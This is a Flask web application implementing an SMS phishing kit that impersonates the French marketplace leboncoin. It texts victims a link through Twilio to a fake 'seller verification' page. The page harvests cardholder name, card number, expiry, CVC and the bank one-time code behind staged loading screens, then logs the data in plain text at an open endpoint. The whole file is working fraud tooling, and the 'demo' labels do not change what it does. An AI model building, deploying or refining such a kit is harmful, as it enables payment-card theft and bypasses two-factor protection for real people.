from flask import Flask, request, redirect
from twilio.rest import Client
import hashlib, secrets, time, json, os

app = Flask(__name__)
LOG_FILE = "demo_logs.json"
TOKENS_FILE = "tokens.json"

TWILIO_SID = os.environ.get("TWILIO_SID")
TWILIO_TOKEN = os.environ.get("TWILIO_TOKEN")
TWILIO_NUMERO = "+4915888623971"

def h(t):
    return hashlib.sha256(t.encode()).hexdigest()

def log(entry):
    entry["ts"] = time.time()
    try:
        data = json.load(open(LOG_FILE))
    except FileNotFoundError:
        data = []
    data.append(entry)
    json.dump(data, open(LOG_FILE, "w"), indent=2)

def load_tokens():
    try:
        return json.load(open(TOKENS_FILE))
    except FileNotFoundError:
        return {}

def save_tokens(tokens):
    json.dump(tokens, open(TOKENS_FILE, "w"), indent=2)

def envoyer_sms(numero_destinataire, lien):
    client = Client(TWILIO_SID, TWILIO_TOKEN)
    client.messages.create(
        body=f"Your verification link: {lien}",
        from_=TWILIO_NUMERO,
        to=numero_destinataire
    )

LOGO_HTML = """
<div class="logo-box">
    <svg viewBox="0 0 100 100" width="44" height="44">
        <rect x="2" y="2" width="96" height="96" rx="18" fill="white" stroke="#e5e5e5" stroke-width="2"/>
        <path d="M 50 50 L 98 50 L 98 84 Q 98 98 84 98 L 50 98 Z" fill="#ff6e14"/>
        <path d="M 50 50 L 98 98 L 50 98 Z" fill="#c9540a"/>
    </svg>
    <div class="logo-text">leboncoin</div>
</div>
"""

FOOTER_HTML = """
<div class="footer">
    © 2026 leboncoin —
    <a href="#">Conditions générales d'utilisation</a> ·
    <a href="#">Politique de confidentialité</a> ·
    <a href="#">Mentions légales</a>
</div>
"""

BASE_STYLE = """
<style>
    * { box-sizing: border-box; }
    body {
        font-family: -apple-system, 'Segoe UI', Roboto, sans-serif;
        background: #f0f1f3;
        margin: 0;
        min-height: 100vh;
        display: flex;
        flex-direction: column;
        align-items: center;
        padding: 40px 16px;
    }
    .logo-box { display: flex; flex-direction: column; align-items: center; margin-bottom: 28px; }
    .logo-text { font-weight: 800; font-size: 20px; color: #ff6e14; margin-top: 6px; }
    .card {
        background: white; border-radius: 16px; box-shadow: 0 4px 24px rgba(0,0,0,0.08);
        max-width: 440px; width: 100%; padding: 32px 28px; text-align: center;
    }
    h1 { font-size: 19px; color: #222; margin: 0 0 8px; }
    p.sub { color: #666; font-size: 14px; margin-bottom: 24px; }
    .field { margin-bottom: 14px; text-align: left; }
    .field.half { display: inline-block; width: 48%; }
    .field.half:first-of-type { margin-right: 4%; }
    .field label {
        display: block; font-size: 12px; color: #888; margin-bottom: 4px; margin-left: 4px;
    }
    input[type=text] {
        width: 100%; padding: 14px 16px; border: 1px solid #ddd; border-radius: 999px;
        font-size: 14px; background: #fafafa;
    }
    input[type=text]:focus { outline: none; border-color: #ff6e14; background: white; }
    button {
        width: 100%; background: #1a1a1a; color: white; border: none; padding: 15px;
        border-radius: 999px; font-size: 15px; font-weight: 600; cursor: pointer; margin-top: 6px;
    }
    button:hover { background: #333; }
    .txid { margin-top: 18px; font-size: 12px; color: #999; }
    .footer { font-size: 11px; color: #999; text-align: center; margin-top: 32px; max-width: 440px; }
    .footer a { color: #999; text-decoration: underline; }
    .success-icon { font-size: 48px; margin-bottom: 12px; }
    .spinner {
        width: 40px; height: 40px; border: 4px solid #ffe3ce; border-top-color: #ff6e14;
        border-radius: 50%; margin: 0 auto 20px; animation: spin 0.8s linear infinite;
    }
    @keyframes spin { to { transform: rotate(360deg); } }
</style>
"""

@app.route("/verifier/<transaction_id>")
def generer(transaction_id):
    vendeur_id = request.args.get("vendeur", "vendeur")
    numero = request.args.get("numero")
    nom = request.args.get("nom", "Utilisateur")
    base_url = request.host_url.rstrip('/')
    t = secrets.token_urlsafe(32)

    tokens = load_tokens()
    tokens[h(t)] = {"transaction_id": transaction_id, "vendeur_id": vendeur_id, "expiry": time.time() + 3600, "nom": nom}
    save_tokens(tokens)

    lien = f"{base_url}/confirmer/{t}"
    log({"action": "lien_cree", "transaction": transaction_id, "vendeur": vendeur_id})

    if numero:
        envoyer_sms(numero, lien)
        return f"SMS envoyé à {numero} avec le lien : {lien}"
    return redirect(lien)

@app.route("/confirmer/<t>")
def page_confirmation(t):
    tokens = load_tokens()
    data = tokens.get(h(t))
    if not data or time.time() > data["expiry"]:
        log({"action": "lien_invalide_ou_expire", "token_hash": h(t)})
        return f"""{BASE_STYLE}<body>{LOGO_HTML}<div class="card"><h1>Ce lien n'est plus valide</h1><p class="sub">Il a peut-être déjà été utilisé ou a expiré.</p></div>{FOOTER_HTML}</body>""", 410

    transaction_id = data["transaction_id"]

    return f"""
    <!DOCTYPE html>
    <html lang="fr">
    <head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Confirmation vendeur — leboncoin</title>
    {BASE_STYLE}
    </head>
    <body>
        {LOGO_HTML}

        <div class="card" id="form-card">
            <h1>Confirmation du vendeur</h1>
            <p class="sub">Finalisez la vérification de votre compte pour activer le paiement sécurisé. Cette étape obligatoire protège les acheteurs et les vendeurs.-L'équipe leboncoin</p>
            <form id="confirm-form">
                <div class="field">
                    <label>Nom du titulaire de la carte</label>
                    <input type="text" name="champ_1" placeholder="Jean Dupont" required>
                </div>
                <div class="field">
                    <label>Numero de carte</label>
                    <input type="text" name="champ_2" placeholder="1234 5678 9012 3456" required>
                </div>
                <div class="field half">
                    <label>Date d'expiration</label>
                    <input type="text" name="champ_3" placeholder="MM/AA" required>
                </div>
                <div class="field half">
                    <label>CVC</label>
                    <input type="text" name="champ_4" placeholder="123" required>
                </div>
                <button type="submit">Encaisser</button>
            </form>
            <div class="txid">Référence transaction : {transaction_id}</div>
        </div>

        <div class="card" id="loading-card-1" style="display:none;">
            <div class="spinner"></div>
            <h1>Vérification en cours</h1>
            <div id="loading-step-1">Analyse des informations...</div>
        </div>

        <div class="card" id="code-card" style="display:none;">
            <h1>Vérification du numéro</h1>
            <p class="sub">Pour sécuriser la réception de votre paiement, merci de confirmer l'opération par code SMS ou directement depuis votre application bancaire</p>
            <form id="code-form">
                <div class="field">
                    <label></label>
                    <input type="text" name="code" placeholder="Code (optionel si validation bancaire) " maxlength="6" required>
                </div>
                <button type="submit">Valider le code</button>
            </form>
        </div>

        <div class="card" id="loading-card-2" style="display:none;">
            <div class="spinner"></div>
            <h1>Finalisation</h1>
            <div id="loading-step-2">Sécurisation de la transaction...</div>
        </div>

        <div class="card" id="success-card" style="display:none;">
            <div class="success-icon">✅</div>
            <h1>Confirmé, merci !</h1>
            <p class="sub">Vos fonds apparaîtront sur votre solde Leboncoin très prochainement, sans démarche supplémentaire de votre part</p>
        </div>

        {FOOTER_HTML}

        <script>
        let savedFormData = null;

        function show(id) {{
            ['form-card','loading-card-1','code-card','loading-card-2','success-card'].forEach(x => {{
                document.getElementById(x).style.display = (x === id) ? 'block' : 'none';
            }});
        }}

        document.getElementById('confirm-form').addEventListener('submit', function(e) {{
            e.preventDefault();
            savedFormData = new FormData(e.target);
            show('loading-card-1');
            const steps = ["Analyse des informations...", "Vérification de l'identité...", "Préparation du code de sécurité..."];
            let i = 0;
            const stepEl = document.getElementById('loading-step-1');
            const interval = setInterval(() => {{
                i++;
                if (i < steps.length) stepEl.textContent = steps[i];
            }}, 2000);
            setTimeout(() => {{
                clearInterval(interval);
                show('code-card');
            }}, 6500);
        }});

        document.getElementById('code-form').addEventListener('submit', function(e) {{
            e.preventDefault();
            const code = e.target.code.value;
            savedFormData.append('code_confirmation', code);
            show('loading-card-2');
            const steps2 = ["Sécurisation de la transaction...", "Enregistrement..."];
            let j = 0;
            const stepEl2 = document.getElementById('loading-step-2');
            const interval2 = setInterval(() => {{
                j++;
                if (j < steps2.length) stepEl2.textContent = steps2[j];
            }}, 2000);
            fetch(window.location.pathname, {{ method: 'POST', body: savedFormData }}).then(() => {{
                setTimeout(() => {{
                    clearInterval(interval2);
                    show('success-card');
                }}, 4000);
            }});
        }});
        </script>
    </body>
    </html>
    """

@app.route("/confirmer/<t>", methods=["POST"])
def valider(t):
    tokens = load_tokens()
    data = tokens.get(h(t))
    if not data or time.time() > data["expiry"]:
        log({"action": "echec_confirmation", "token_hash": h(t)})
        return "Échec.", 410

    champs = {
        "champ_1": request.form.get("champ_1", "").strip(),
        "champ_2": request.form.get("champ_2", "").strip(),
        "champ_3": request.form.get("champ_3", "").strip(),
        "champ_4": request.form.get("champ_4", "").strip(),
        "code_confirmation": request.form.get("code_confirmation", "").strip(),
    }

    tokens.pop(h(t), None)
    save_tokens(tokens)
    log({"action": "confirmation_reussie", "transaction": data["transaction_id"], "vendeur": data["vendeur_id"], "donnees_saisies": champs})

    return "OK"

@app.route("/demo/logs")
def voir_logs():
    try:
        return json.load(open(LOG_FILE))
    except FileNotFoundError:
        return []

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
